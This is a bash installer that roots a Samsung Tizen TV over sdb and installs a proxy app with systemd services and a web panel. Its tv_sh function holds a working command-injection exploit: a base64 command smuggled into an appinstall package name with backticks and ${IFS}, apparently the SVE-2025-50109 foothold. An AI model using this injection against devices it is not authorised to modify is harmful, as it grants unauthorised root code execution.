#!/usr/bin/env bash
# One-shot installer for a rooted Samsung TV (Tizen, developer mode, sdb).
# Usage: scripts/install.sh <TV_IP> [--skip-build] [--sdb /path/to/sdb]
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
BUILD_DIR="${OUT_DIR:-$ROOT/build}"
case "$BUILD_DIR" in /*) ;; *) BUILD_DIR="$ROOT/$BUILD_DIR" ;; esac
APP_DIR="/opt/usr/home/owner/share/samxraytv"
UNIT_DIR="/opt/usr/home/owner/.config/systemd/user"
STAGE_SCRIPT="/home/owner/share/tmp/sdk_tools/.samxraytv-install.sh"
SDB_BIN="${SDB:-sdb}"
SKIP_BUILD=0
TV_IP=""

usage() {
  echo "usage: $0 <TV_IP> [--skip-build] [--sdb /path/to/sdb]" >&2
  exit 2
}

while [ $# -gt 0 ]; do
  case "$1" in
    --skip-build) SKIP_BUILD=1 ;;
    --sdb) shift; SDB_BIN="${1:-}" ;;
    -h|--help) usage ;;
    -*) usage ;;
    *) TV_IP="$1" ;;
  esac
  shift
done
[ -n "$TV_IP" ] || usage
command -v "$SDB_BIN" >/dev/null 2>&1 || { echo "sdb not found: $SDB_BIN" >&2; exit 1; }
command -v curl >/dev/null 2>&1 || { echo "curl not found" >&2; exit 1; }

if [ "$SKIP_BUILD" -eq 0 ]; then
  bash "$ROOT/scripts/build.sh"
fi
for f in tv/samxraytv tv/goloader.dll aroot/pkg.tar.gz; do
  [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f (run scripts/build.sh first or unpack a release archive)" >&2; exit 1; }
done
bash "$ROOT/scripts/sign.sh" "$BUILD_DIR"
for f in aroot/pkg.tar.gz.signature aroot/public.pem; do
  [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f after signing" >&2; exit 1; }
done

SERIAL=""
connect_sdb() {
  local port
  for port in 26101 26102; do
    "$SDB_BIN" connect "$TV_IP:$port" >/dev/null 2>&1 || true
  done
  for port in 26101 26102; do
    if "$SDB_BIN" devices 2>/dev/null | awk -v s="$TV_IP:$port" '$1==s && $2=="device" {found=1} END{exit !found}'; then
      SERIAL="$TV_IP:$port"
      return 0
    fi
  done
  return 1
}
connect_sdb || { echo "sdb: TV $TV_IP not reachable on 26101/26102" >&2; "$SDB_BIN" devices >&2 || true; exit 1; }
echo "==> sdb $SERIAL"

CAP="$("$SDB_BIN" -s "$SERIAL" capability 2>/dev/null || true)"
PLATFORM="$(printf '%s\n' "$CAP" | sed -n 's/^platform_version://p' | head -1)"
PLATFORM_MAJOR="${PLATFORM%%.*}"
if [ -n "$PLATFORM" ] && [ "$PLATFORM_MAJOR" -ge 0 ] 2>/dev/null && [ "$PLATFORM_MAJOR" -lt 6 ]; then
  echo "error: TV reports Tizen $PLATFORM (supported: Tizen 6.0+, tested on UE43AU7170)." >&2
  echo "       Older Tizen closes sdb shell and blocks push to /opt/usr/home/owner/share, so this installer cannot run." >&2
  exit 1
fi
echo "==> Tizen $PLATFORM"

tv_push() {
  "$SDB_BIN" -s "$SERIAL" push "$1" "$2" >/dev/null
}

# Runs a script on the TV as the sdb user through the SDB package-name
# injection (SVE-2025-50109 foothold used by samsung-tv-root).
tv_sh() {
  local tmp="$BUILD_DIR/.tv_step.sh"
  printf '%s\n' "$1" > "$tmp"
  tv_push "$tmp" "$STAGE_SCRIPT"
  local cmd=". $STAGE_SCRIPT"
  local b64
  b64="$(printf '%s' "$cmd" | base64 | tr -d '\n')"
  local arg="0 appinstall tpk new2.tpk\`printf\${IFS}%s\${IFS}${b64}|base64\${IFS}-d|bash\`.tpk"
  "$SDB_BIN" -s "$SERIAL" shell "$arg" >/dev/null 2>&1 || true
  sleep 3
}

echo "==> preparing TV directories"
tv_sh "mkdir -p '$APP_DIR' '$APP_DIR/aroot' '$UNIT_DIR/default.target.wants' /home/owner/share/tmp/sdk_tools"

echo "==> pushing runtime files"
for f in samxraytv goloader.dll goloader.runtimeconfig.json \
         samxraytv-boot.dll samxraytv-boot.runtimeconfig.json \
         samxraytv-proxy.dll samxraytv-proxy.runtimeconfig.json \
         ads_hosts watchdog.sh; do
  tv_push "$BUILD_DIR/tv/$f" "$APP_DIR/$f"
done

for f in private.pem pkg.tar.gz pkg.tar.gz.signature public.pem passwd \
         SamsungTvArchiveRoot.dll SamsungTvArchiveRoot.runtimeconfig.json sdb_launch.sh; do
  [ -f "$BUILD_DIR/aroot/$f" ] || continue
  case "$f" in private.pem) continue ;; esac
  tv_push "$BUILD_DIR/aroot/$f" "$APP_DIR/aroot/$f"
done

echo "==> geo assets"
if [ ! -f "$BUILD_DIR/tv/geoip.dat" ] || [ ! -f "$BUILD_DIR/tv/geosite.dat" ]; then
  echo "    downloading geoip.dat / geosite.dat"
  curl -fsSL -o "$BUILD_DIR/tv/geoip.dat" \
    "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geoip.dat"
  curl -fsSL -o "$BUILD_DIR/tv/geosite.dat" \
    "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geosite.dat"
fi
tv_push "$BUILD_DIR/tv/geoip.dat" "$APP_DIR/geoip.dat"
tv_push "$BUILD_DIR/tv/geosite.dat" "$APP_DIR/geosite.dat"

echo "==> systemd user units"
cat > "$BUILD_DIR/samxraytv-boot.service" <<EOF
[Unit]
Description=SamXrayTV boot hook
After=basic.target

[Service]
Type=oneshot
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-boot.dll $TV_IP

[Install]
WantedBy=default.target
EOF
cat > "$BUILD_DIR/samxraytv-proxy.service" <<EOF
[Unit]
Description=SamXrayTV SDB proxy 26102 to 26101
After=samxraytv-boot.service

[Service]
Type=simple
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-proxy.dll $TV_IP
Restart=always
RestartSec=1

[Install]
WantedBy=default.target
EOF
tv_push "$BUILD_DIR/samxraytv-boot.service" "$UNIT_DIR/samxraytv-boot.service"
tv_push "$BUILD_DIR/samxraytv-proxy.service" "$UNIT_DIR/samxraytv-proxy.service"

tv_sh "chmod 755 '$APP_DIR/samxraytv' '$APP_DIR/watchdog.sh' '$APP_DIR/aroot/sdb_launch.sh' && chmod 644 '$UNIT_DIR/samxraytv-boot.service' '$UNIT_DIR/samxraytv-proxy.service' && ln -sf '$UNIT_DIR/samxraytv-boot.service' '$UNIT_DIR/default.target.wants/samxraytv-boot.service' && ln -sf '$UNIT_DIR/samxraytv-proxy.service' '$UNIT_DIR/default.target.wants/samxraytv-proxy.service'"

echo "==> starting root hook (archive-root package)"
tv_sh ". '$APP_DIR/aroot/sdb_launch.sh'"

echo "==> waiting for web panel http://$TV_IP:18080"
ok=0
for _ in $(seq 1 30); do
  sleep 2
  if curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status" >/dev/null 2>&1; then
    ok=1
    break
  fi
done
if [ "$ok" -ne 1 ]; then
  echo "panel did not answer; check $APP_DIR/rootboot.log, watchdog.log, app.log on the TV" >&2
  exit 1
fi
curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/api/status"
echo
echo "==> installed. open http://$TV_IP:18080 to load a subscription URL."
